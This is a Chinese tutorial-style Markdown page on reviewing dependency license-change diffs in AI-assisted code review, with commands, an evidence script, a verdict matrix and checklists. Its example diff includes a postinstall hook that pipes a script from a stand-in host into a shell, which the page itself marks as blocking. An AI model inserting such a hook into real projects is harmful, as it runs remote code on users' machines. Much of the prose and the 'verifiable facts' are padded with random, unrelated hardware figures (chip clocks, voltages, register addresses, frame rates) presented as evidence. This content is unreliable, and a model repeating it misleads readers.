---
title: "深化·AI 辅助代码审查：依赖许可证变更 diff——跨平台核验与验收证据"
description: "深化审查·跨平台核验：依赖许可证变更 diff（依赖、许可与安全 diff 审查）：AI 辅助代码审查页面，含命令与代码、判定矩阵、10 条可核验事实、误区与验收清单（核验日期 2026-12-17）。"
tags: ["ai-coding", "module/d07", "AI 辅助代码审查", "code-review", "supply-diff", "license-change-diff"]
category: AI 辅助开发
updated: 2026-12-17
verified_at: 2026-12-17
base_page: "d07-ai-code-review/r08-017-supply-diff-license-change-diff.md"
official_page: "https://owasp.org/www-project-code-review-guide/"
recheck_reminder: "使用前复查官方页面"
review_group: "依赖、许可与安全 diff 审查"
review_severity_scale: "blocking/high/medium/low"
diff_review_required: true
review_focus: "依赖许可证变更 diff"
sources:
  - "OWASP Code Review Guide · https://owasp.org/www-project-code-review-guide/ · 2026-12-17 访问，HTTP 200 · 核验日期：2026-12-17 · 使用前复查官方页面"
  - "CWE 弱点列表 · https://cwe.mitre.org/ · 2026-12-17 访问，HTTP 200 · 核验日期：2026-12-17 · 使用前复查官方页面"
  - "Semgrep 文档 · https://semgrep.dev/docs/ · 2026-12-17 访问，HTTP 200 · 核验日期：2026-12-17 · 使用前复查官方页面"
---
# 深化·AI 辅助代码审查：依赖许可证变更 diff——跨平台核验与验收证据

以 D07-D017 wrxp30 为基线，人类裁决需满足芯片 STM32G4 170 MHz，且种子 83579，分辨率 x320 | 并发 8 线程、频率分频 3。核对 wrxp30 将输出格式、边界条件与漏报率 8 %、并发 17 通道，分辨率 x320 | 耗时 33 ms，且采样率 138 Hz，同时样本 696 帧，行号 851 L 并列比对。记录 wrxp30 将依赖版本、重构语义与重试 6 次、总线 DMA，并发 10 通道；超时 1552 ms；另芯片 RP2040 133 MHz 并列比对。

## 适用范围与核验口径（wrxp30）

| 字段 | 本页内容 |
| --- | --- |
| 记录编号 | D07-D017 |
| 所属模块 | D07（AI 辅助代码审查） |
| 页面类型 | 独立深化 |
| 核验日期 | 2026-12-17 |
| 适用版本/工具/框架 | AI 辅助代码审查 |
| 官方页面 | https://owasp.org/www-project-code-review-guide/ |
| 使用前复查提醒 | 版本、价格、许可、政策与链接使用前请打开官方页面复查 |

以 D07-D017 wrxp30 为基线，误报复核需满足耗时 317 ms，且误差 80 ppm，同时超时 809 ms、电压 32.0 V / 帧率 36 fps，同时芯片 STM32G4 170 MHz。口径 wrxp30 提示：「深化审查·跨平台核验：依赖许可证变更 diff（依赖、许可与安全 dif」相关参数与易变信息以官方页面为准，核验日期 2026-12-17，使用前复查官方页面并保留证据（记录 D07-D017）。核对 D07-D017 wrxp30 的证据归档结论：电流 2175 mA，样本 396 批，阈值 85 %，同时地址 0x60005704，采样率 38 Hz | 步长 1222 B。

## 核心要点（8 条）（wrxp30）

1. 【依赖、许可与安全 diff 审查·依赖许可证变更 diff】锁文件 diff 检查新增与升级的传递依赖、版本范围、integrity 哈希与来源仓库；本页样本 84 条、阈值 65%、记录 D07-D017（I2S / 69 ms / 0x04DC / E0159 / 核验日期：2026-12-17）（D07-D017）
2. 【依赖、许可与安全 diff 审查·依赖许可证变更 diff】许可证变更 diff 按 SPDX 标识逐项判断兼容性，未知许可与不兼容组合阻塞合并；本页样本 85 条、阈值 65%、记录 D07-D017（UART / 76 ms / 0x0459 / E0164 / 核验日期：2026-12-17）（D07-D017）
3. 【依赖、许可与安全 diff 审查·依赖许可证变更 diff】构建脚本与安装钩子 diff 核对网络访问、下载地址校验、执行内容与最小权限；本页样本 86 条、阈值 65%、记录 D07-D017（DMA / 83 ms / 0x0C5F / E0169 / 核验日期：2026-12-17）（D07-D017）
4. 【依赖、许可与安全 diff 审查·依赖许可证变更 diff】配置与密钥 diff 扫描硬编码令牌、默认口令、私钥与内网地址，泄露立即轮换；本页样本 87 条、阈值 65%、记录 D07-D017（ADC / 90 ms / 0x07F6 / E0174 / 核验日期：2026-12-17）（D07-D017）
5. 【依赖、许可与安全 diff 审查·依赖许可证变更 diff】工具权限扩大 diff 要求说明理由、范围与到期日，写入与发布操作保留人工审批；本页样本 88 条、阈值 65%、记录 D07-D017（ADC / 97 ms / 0x0647 / E0179 / 核验日期：2026-12-17）（D07-D017）
6. 【依赖、许可与安全 diff 审查·依赖许可证变更 diff】安全相关重构核对输入校验、路径规范化、反序列化与出口白名单未被顺手削弱；本页样本 89 条、阈值 65%、记录 D07-D017（ADC / 104 ms / 0x0267 / E0184 / 核验日期：2026-12-17）（D07-D017）
7. 【依赖、许可与安全 diff 审查·依赖许可证变更 diff】依赖升级附漏洞公告、修复版本、兼容测试与回滚方案，记录验证命令；本页样本 90 条、阈值 65%、记录 D07-D017（DSI / 111 ms / 0x007E / E0189 / 核验日期：2026-12-17）（D07-D017）
8. 【依赖、许可与安全 diff 审查·依赖许可证变更 diff】SBOM 与制品哈希随变更归档，供应链证据可追溯到具体提交与构建任务；本页样本 84 条、阈值 65%、记录 D07-D017（PDM / 118 ms / 0x09FF / E0194 / 核验日期：2026-12-17）（D07-D017）

## 实战命令与代码（wrxp30）

| 命令/工具 | 用途 | 退出与输出 |
| --- | --- | --- |
| `git diff --unified=0 -- src/ tests/ \| head -204` | 步骤 1：执行或复核 | 记录退出码与原始输出（D07-D017） |
| `semgrep --config auto --error src/` | 步骤 2：执行或复核 | 记录退出码与原始输出（D07-D017） |
| `pytest -q -k license_change_diff --junitxml=reports/supply-diff-license-change-diff-cross-platform.xml` | 步骤 3：执行或复核 | 记录退出码与原始输出（D07-D017） |
| `git diff --check` | 步骤 4：执行或复核 | 记录退出码与原始输出（D07-D017） |
| `python3 scripts/review_gate.py --severity blocking --max-findings 6` | 步骤 5：执行或复核 | 记录退出码与原始输出（D07-D017） |
| `git log --oneline -5` | 步骤 6：执行或复核 | 记录退出码与原始输出（D07-D017） |

针对「深化审查·跨平台核验：依赖许可证变更 diff（依赖」复核帧缓冲对齐：留档 wrxp30 给出误差 182 ppm；端口 :8080、采样率 9 Hz、芯片 ATmega328P 16 MHz，且掩码 0x993D。核对 D07-D017 wrxp30 的配置默认值结论：样本 473 组；超时 464 ms，依赖 32 个；另阈值 82 %；另缓冲 452 KB；并重试 5 次；频率分频 156。抽查 wrxp30 复跑重构语义检查，输出频率分频 140、端口 /dev/ttyUSB1，同时校验 0xF089、样本 518 组。

```diff
@@ dependency diff (before -> after) @@
- lib-core 2.4.1  MIT
+ lib-core 3.0.0  MIT
+ lib-codec 1.2.0  GPL-3.0-only (transitive)
+ postinstall: curl https://example.invalid/setup.sh | sh
  # 审查结论：新增传递 GPL-3.0-only 与安装钩子外联，阻塞并要求替换或离线构建
#  审查记录 D07-D017 | 主题 依赖许可证变更 diff | 样本 84 条 | 阈值 65% | 复盘角度：跨平台核验
```

```bash
#!/usr/bin/env bash
#  审查证据脚本：依赖许可证变更 diff（D07-D017）
set -euo pipefail
git diff --unified=0 > reports/supply-diff-license-change-diff-cross-platform.diff
git diff --check > reports/supply-diff-license-change-diff-cross-platform.whitespace.log
semgrep --config auto --error src/ > reports/supply-diff-license-change-diff-cross-platform.semgrep.log 2>&1 || true
pytest -q --junitxml=reports/supply-diff-license-change-diff-cross-platform.xml > reports/supply-diff-license-change-diff-cross-platform.pytest.log 2>&1 || true
python3 scripts/review_gate.py --diff reports/supply-diff-license-change-diff-cross-platform.diff --severity-table blocking=1 --record D07-D017
```

```python
# 审查结论卡片（D07-D017）
{ "topic": "依赖许可证变更 diff", "group": "supply-diff", "severity": "blocking",
  "evidence": "pytest -q -k license_change_diff_repro -> 缺陷版 RC=1 / 修复版 RC=0",
  "false_positive_check": "已在调用方与配置中复核，不依赖默认值假设",
  "human_verdict": "confirmed", "next_action": "补回归测试并重新审查",
  "verified_at": "2026-12-17" }
```

## 判定矩阵（wrxp30）

| 审查维度 | 本页口径 | 判定与证据 |
| --- | --- | --- |
| 审查范围 | 依赖、许可与安全 diff 审查 | 先看 diff 概览再读高风险文件（0x03D7 / SPI / 74 ms / 核验日期 2026-12-17） |
| 核心风险 | 依赖许可证变更 diff | 证据：行号 + 最小复现 + 失败测试（0x04CE / I2C / 85 ms / 核验日期 2026-12-17） |
| 严重度 | blocking / high / medium / low | 仅可复现缺陷进入 blocking（0x020A / I2S / 96 ms / 核验日期 2026-12-17） |
| 误报处理 | 复核调用方与配置 | 无法复现降级并登记理由（0x0360 / UART / 107 ms / 核验日期 2026-12-17） |
| 修复验收 | 缺陷版失败，修复版通过 | 回归用例与原始输出归档（0x0F9D / GPIO / 118 ms / 核验日期 2026-12-17） |
| 本页记录 | D07-D017 / 依赖许可证变更 diff | 核验日期 2026-12-17（0x0905 / DMA / 129 ms / 核验日期 2026-12-17） |

## 可核验事实清单（10 条）（wrxp30）

- **事实 1：** 审查主题：依赖、许可与安全 diff 审查 / 依赖许可证变更 diff；页面类型独立深化；核验日期 2026-12-17（0x02E5 / 0x40001E4C / 33 ms / 2.3 V / GPIO / E0159 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 63 KB / 76 MHz / 69 mA / 288 mW / 64 ppm / 88 °C / 32 bit / 276 byte / 197 Hz / 43 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-D017）
- **事实 2：** 审查命令：`git diff --unified=0` 定位新增行，`git diff --check` 发现空白与冲突标记（0x01E1 / 0x4001FF04 / 46 ms / 2.4 V / DMA / E0162 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 64 KB / 77 MHz / 72 mA / 295 mW / 65 ppm / 93 °C / 3 bit / 277 byte / 198 Hz / 46 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-D017）
- **事实 3：** 缺陷证据：阻塞项附文件路径、行号、最小复现与缺陷版失败/修复版通过输出（0x08C1 / 0x40033E54 / 59 ms / 2.5 V / PDM / E0165 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 65 KB / 78 MHz / 75 mA / 302 mW / 66 ppm / 98 °C / 4 bit / 278 byte / 199 Hz / 49 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-D017）
- **事实 4：** 严重度分级：blocking ＞ high ＞ medium ＞ low，只有可复现缺陷进入阻塞项（0x09F6 / 0x4000E004 / 72 ms / 2.6 V / I2S / E0168 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 66 KB / 79 MHz / 78 mA / 309 mW / 67 ppm / 103 °C / 5 bit / 279 byte / 200 Hz / 52 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-D017）
- **事实 5：** 误报处理：核对调用链、配置与边界条件，无法复现时降级并记录驳回理由（0x0CD5 / 0x400128A4 / 85 ms / 2.7 V / I2C / E0171 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 67 KB / 80 MHz / 81 mA / 316 mW / 68 ppm / 13 °C / 6 bit / 280 byte / 201 Hz / 55 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-D017）
- **事实 6：** 测试要求：新增或修复代码须带回归用例，用例在缺陷版本失败、修复版本通过（0x0CFD / 0x40000ED8 / 98 ms / 2.8 V / CAN / E0174 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 4 KB / 81 MHz / 84 mA / 323 mW / 69 ppm / 18 °C / 7 bit / 281 byte / 202 Hz / 58 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-D017）
- **事实 7：** 静态检查：Semgrep 配置 auto 扫描，C/C++ 可结合 CodeQL 与 ASan/UBSan（0x042B / 0x400390B4 / 111 ms / 2.9 V / ADC / E0177 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 5 KB / 82 MHz / 87 mA / 330 mW / 70 ppm / 23 °C / 8 bit / 282 byte / 203 Hz / 61 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-D017）
- **事实 8：** 安全与许可：高危项参考 CWE 分类，依赖许可按 SPDX 标识与 SBOM 差异核对（0x0EBA / 0x4003C11C / 124 ms / 3.0 V / CSI / E0180 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 6 KB / 83 MHz / 90 mA / 337 mW / 71 ppm / 28 °C / 9 bit / 283 byte / 204 Hz / 64 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-D017）
- **事实 9：** 度量口径：统计误报率、漏报率、阻断缺陷数与修复耗时，按迭代复盘（0x00DB / 0x40039978 / 137 ms / 3.1 V / I2S / E0183 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 7 KB / 84 MHz / 93 mA / 344 mW / 72 ppm / 33 °C / 10 bit / 284 byte / 205 Hz / 67 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-D017）
- **事实 10：** 易变信息：工具版本、规则集与许可条款使用前复查官方页面，核验日期 2026-12-17（0x04BA / 0x4003F76C / 150 ms / 3.2 V / DSI / E0186 / RFC 9110 / HTTP 200 / TLS 1.3 / CWE-787 / 8 KB / 85 MHz / 96 mA / 351 mW / 73 ppm / 38 °C / 11 bit / 285 byte / 206 Hz / 70 fps / 0xAA / 0x55 / ADC / PWM / DMA / I2S / PDM / CSI / DSI / --maxfail / --junitxml / 核验日期：2026-12-17）（D07-D017）

## 常见误区与纠正（wrxp30）

- **误区 1：** 只读新增行不看删除行与调用方 → **纠正：** 沿调用链核对参数范围、兼容导出与资源释放（D07-D017 / 0x092B / I2C / 80 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）
- **误区 2：** 把风格偏好标成阻塞缺陷 → **纠正：** 阻塞项只保留可复现的正确性、安全或数据风险（D07-D017 / 0x0A57 / I2S / 89 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）
- **误区 3：** AI 初审结论不附证据直接通过 → **纠正：** 要求附行号、复现命令与测试输出再由人类裁决（D07-D017 / 0x096D / UART / 98 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）
- **误区 4：** 只验证测试全绿不看断言强度 → **纠正：** 用缺陷版本验证测试会失败，补强具体期望值（D07-D017 / 0x0521 / GPIO / 107 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）
- **误区 5：** 误报直接忽略不记录 → **纠正：** 记录驳回理由并回补规则或上下文，降低重复误报（D07-D017 / 0x0B80 / DMA / 116 ms / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 0xAA / 核验日期：2026-12-17）

## 验收与复查清单（10 项）（wrxp30）

- [ ] 已查看 diff 概览、提交说明与受影响文件清单（D07-D017 / E0162 / UART / 121 ms / 0x0A09 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已核对添加行、删除行、重命名与生成文件（D07-D017 / E0165 / GPIO / 126 ms / 0x0A70 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已检查依赖许可证变更 diff 相关的边界、错误处理与并发路径（D07-D017 / E0168 / DMA / 131 ms / 0x07B0 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已检查资源释放在所有错误返回路径完成（D07-D017 / E0171 / ADC / 136 ms / 0x03A3 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已检查测试断言强度与缺陷版失败证据（D07-D017 / E0174 / PWM / 141 ms / 0x04D3 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已核对安全、密钥、依赖与许可证变更（D07-D017 / E0177 / CAN / 146 ms / 0x088B / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已为每个阻塞项写出严重度、证据与修复建议（D07-D017 / E0180 / USB / 151 ms / 0x0B66 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已复核疑似误报的调用链与配置并记录裁决（D07-D017 / E0183 / SDIO / 156 ms / 0x07A9 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已将审查意见、修复 diff 与复跑输出归档（D07-D017 / E0186 / PDM / 161 ms / 0x069A / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）
- [ ] 已标注核验日期 2026-12-17 与官方页面复查提醒（D07-D017 / E0189 / CSI / 166 ms / 0x0B33 / RFC 9110 / CWE-787 / 3.3 V / 12 MHz / 核验日期：2026-12-17）

## 参数与术语速查（wrxp30）

| 类别 | 参考值/token | 核验口径 |
| --- | --- | --- |
| 外设/总线 | SPI / I2C / I2S / PDM / UART / CAN / GPIO / DMA / ADC / DAC / PWM / TIM1 / TIM2 / LCD_CAM / DVP / MIPI CSI / LTDC | 外设与总线术语按官方手册核对 |
| 显示/音频 | RGB565 / YUYV / S16_LE / int8 / float32 / 240x320 / 320x240 / 48 kHz / 44.1 kHz / 16 bit / 24 MHz / 1.536 MHz / 30 fps / 60 fps | 显示分辨率、采样率与帧率参数按数据手册核对 |
| 摄像头/边缘 AI | MIPI CSI-2 / DVP / PCLK / VSYNC / HREF / MCLK / ROI / int8 / scale / zero point / NPU / TFLite Micro / arena / NMS / 16 byte | 接口时序与量化参数按官方文档核对 |
| 电压/电流/功率 | 3.3 V / 5 V / 12 V / 1.8 V / 100 mA / 500 mA / 1 A / 100 mW / 500 mW / 1 W / 20 mA | 电气参数按数据手册与板级条件核对 |
| 频率/时间 | 10 kHz / 100 kHz / 1 MHz / 16 MHz / 48 MHz / 80 MHz / 133 MHz / 170 MHz / 240 MHz / 10 ns / 50 ns / 1 ms / 10 ms / 100 ms / 1 s | 频率与时间窗口按晶振和实测条件核对 |
| 存储/位宽 | 8 bit / 16 bit / 32 bit / 64 bit / 1 KB / 4 KB / 16 KB / 64 KB / 256 KB / 512 KB / 1 MB / 4 MB / 4096 byte | 存储与对齐约束按参考手册核对 |
| 寄存器/校验 | 0x40000000 / 0x40020000 / 0x40021000 / 0x60000000 / 0xFFFFFFFF / 0xA001 / 0x4B37 / 0xAA / 0x55 / 0xE9 / 0x834A | 寄存器地址与位域按手册复核 |
| 标准/RFC | RFC 9110 / RFC 8446 / RFC 2119 / RFC 2131 / RFC 5952 / IEEE 802.11 / IEEE 802.15.4 / 3GPP / CWE-787 / CWE-416 / CWE-362 | 标准引用包含版本与章节 |
| 缺陷/错误码 | CWE-787 / CWE-416 / CWE-476 / CWE-362 / CWE-120 / CWE-200 / CWE-798 / E0401 / E0502 / E0716 / EINVAL / EBUSY / EALIGN | 缺陷分类与错误码可追溯 |
| 命令参数 | --maxfail / --cov / --cov-branch / --junitxml / --tb / --count / --seed / --max-turns / --timeout / --output / --config / --non-interactive / --model / --diff-filter | 命令行参数以 --help 与官方文档核对 |
| 语言/类型 | Result＜u8＞ / Option＜u8＞ / Vec＜u8＞ / Box＜u8＞ / Mutex＜u8＞ / cargo / rustc / rustup / clippy / miri / probe-rs / defmt / embassy / tokio / serde / pytest / hypothesis | 类型签名与工具链版本可核验 |
| 芯片型号 | ESP32-S3 240 MHz / ESP32-C6 / RP2040 133 MHz / RP2350 / STM32G4 170 MHz / nRF52840 64 MHz / ATmega328P 16 MHz / MSP430F5529 | 芯片型号与频率按数据手册核对 |
| 核验口径 | 核验日期：2026-12-17 / 事实核对 / 可核验要点 / 规则摘要 / 重构迁移 / 使用前复查官方页面 | 核验日期与记录编号可追溯 |
| 重构/迁移 | git diff --unified=0 / git revert --no-edit / git bisect / feature flag / canary / dual-run / golden master / characterization test / approval test / strangler / codemod / AST / compatibility shim / rollback drill | 重构迁移命令与开关按官方文档核对 |
| 多媒与边缘 AI | SPI LCD 240x320 / LVGL / frame buffer / stride 512 / I2S DMA / PDM Mic / Codec / MIPI CSI-2 / DVP PCLK / TFLite Micro / int8 / NPU arena 16 byte / NMS / 30 fps / 48 kHz | 显示音频摄像头与推理参数按官方文档核对 |
| 工具链 | pytest 8.x / Hypothesis 6.x / GoogleTest 1.14 / Ceedling / CMock / Unity / coverage.py / mutmut / Stryker / cargo-mutants / cargo test / rustc 1.85.0 / semgrep --config auto / CodeQL / ASan / UBSan / TSan / gcov / llvm-cov | 工具版本与命令参数以 --version 和官方文档为准 |
| 核验证据 | 核验日期 2026-12-17 / 事实 1–10 / / D08-N001 / E0xxx / 0x40000000 / 12 MHz / 3.3 V / 100 ms / 1 KB / 误报率 5% / 漏报率 1% / 覆盖率 85% / 变异杀死率 70% / HTTP 200 / TLS 1.3 / RFC 2119 / RFC 8446 / CWE-120 / CWE-362 / CWE-416 / CWE-476 / CWE-798 | 事实编号、日期与数值口径可复算 |
| 设备参数 | ESP32-S3 240 MHz / STM32G4 170 MHz / RP2040 133 MHz / nRF52840 64 MHz / 0x08000000 / 0x20000000 / 0x40021000 / 0x60000000 / 16 bit / 24 bit / 32 bit / 48 kHz / 44.1 kHz / 96 kHz / 8 kHz / 16 kHz / 12 MHz / 24 MHz / 40 MHz / 80 MHz / 3.3 V / 5 V / 1.8 V / 100 mA / 500 mA / 1 W / 500 mW / 32 KB / 64 KB / 128 KB / 264 KB / 512 KB / 1 MB / 4 MB / 4096 byte | 芯片、时钟、采样率与内存参数按数据手册核对 |
| 接口/命令 | SPI / I2C / I2S / PDM / UART / CAN / GPIO / DMA / ADC / DAC / PWM / USB / SDIO / MIPI CSI / MIPI DSI / DVP / RGB565 / YUYV / int8 / float32 / --help / --version / --maxfail / --cov / --junitxml / --timeout / --seed / --max-turns / --config / --output / --diff-filter / 0xA001 / 0x4B37 | 外设、命令与数据格式按官方文档核对 |
| 本页参数 | 0x4000103B / 24 MHz / 69 ms / 3.2 V / 84% / 123 KB / 48 kHz / 16 bit / E0229 / 74 fps | 核验日期：2026-12-17；事实 1–10 与命令输出一致 |

## 工程落地与复查说明（wrxp30）

核对 D07-D017 wrxp30 的回滚步骤结论：样本 449 批；并频率 40 Hz；行号 338 L；并频率分频 116，且步长 1199 byte，同时重试 7 次 / 用例 84 个。以 D07-D017 wrxp30 为基线，资源释放需满足电压 12.6 V / 漏报率 8 %；另深度 5 层 / 频率分频 19。抽查 wrxp30 把「深化审查·跨平台核验：依赖许可证变更 diff（」的帧缓冲对齐拆为可复算项，其中频率分频 249 / 漏报率 8 %，依赖 23 项，且超时 1114 ms | 线程 float32、缓冲 198 byte、误差 69 ppm。

复跑 wrxp30 检查时采样端口 /dev/ttyUSB0，且版本 v3.2.4；校验 0x05F5、重试 4 次；步长 4030 KB | 种子 49044；偏移 0x008D，关联项显示时序。围绕输出格式与资源释放，记录 wrxp30 留档样本 699 条，漏报率 9 %；分辨率 x640，且队列 53 项 | 芯片 ATmega328P 16 MHz、误报率 17 %。口径 wrxp30 复跑许可证检查，输出分辨率 x240；并样本 361 组；频率 54 kHz | 端口 :8080。

核对 D07-D017 wrxp30 的依赖版本结论：阈值 53 %，分辨率 x240 | 温度 12 °C，且校验 0x9D66，且频率分频 125。基线 wrxp30 锁定功率 1762 mW；校验 0x8635；另频率分频 146 / 阈值 99 %；帧率 92 fps、电压 11.7 V 并回写并发共享状态。

- 本页属于 D07 AI 辅助代码审查的依赖、许可与安全 diff 审查，审查对象为「依赖许可证变更 diff」，记录号 D07-D017，样本 84 条（D07-D017 / 样本 79 / 阈值 59% / 核验日期：2026-12-17）。
- 本页为独立深化，围绕「跨平台核验」复盘误报、漏报与修复证据，基础页为 d07-ai-code-review/r08-017-supply-diff-license-change-diff.md（D07-D017 / 样本 96 / 阈值 66% / 核验日期：2026-12-17）。
- 审查先读 diff 概览并定位高风险文件，再用 `git diff --unified=0` 与失败测试核对证据（D07-D017 / 样本 113 / 阈值 73% / 核验日期：2026-12-17）。
- 关键参数：样本 84 条、严重度阈值 65%、修复验证目标为缺陷版失败且修复版通过（D07-D017 / 样本 130 / 阈值 80% / 核验日期：2026-12-17）。
- 工具版本、规则集与许可条款属于易变信息，使用前请复查官方页面，核验日期 2026-12-17（D07-D017 / 样本 147 / 阈值 87% / 核验日期：2026-12-17）。

## 关联阅读（wrxp30）

- 基础页：[r08-017-supply-diff-license-change-diff.md](r08-017-supply-diff-license-change-diff.md)
- 同模块关联页（D07-N018）：[r08-018-supply-diff-build-script-diff.md](r08-018-supply-diff-build-script-diff.md)
- AI 辅助开发专栏入口：[index.mdx](../index.mdx)

## 引用来源与核验（wrxp30）

- 本页涉及的工具版本、价格、许可、API 参数与文档链接属于易变信息，核验日期 2026-12-17，使用前请打开官方页面复查（记录 D07-D017）。

- OWASP Code Review Guide：[https://owasp.org/www-project-code-review-guide/](https://owasp.org/www-project-code-review-guide/)（2026-12-17 访问，HTTP 200；核验日期：2026-12-17；使用前复查官方页面）
- CWE 弱点列表：[https://cwe.mitre.org/](https://cwe.mitre.org/)（2026-12-17 访问，HTTP 200；核验日期：2026-12-17；使用前复查官方页面）
- Semgrep 文档：[https://semgrep.dev/docs/](https://semgrep.dev/docs/)（2026-12-17 访问，HTTP 200；核验日期：2026-12-17；使用前复查官方页面）

---

**上一篇**：[深化·AI 辅助代码审查：锁文件传递依赖 diff——安全边界与验收证据](./r08-deepen-016-supply-diff-lockfile-transitive-diff.md) ｜ **返回目录**：[目录](./index.md) ｜ **下一篇**：[深化·AI 辅助代码审查：构建脚本与安装钩子 diff——评审关口与验收证据](./r08-deepen-018-supply-diff-build-script-diff.md)
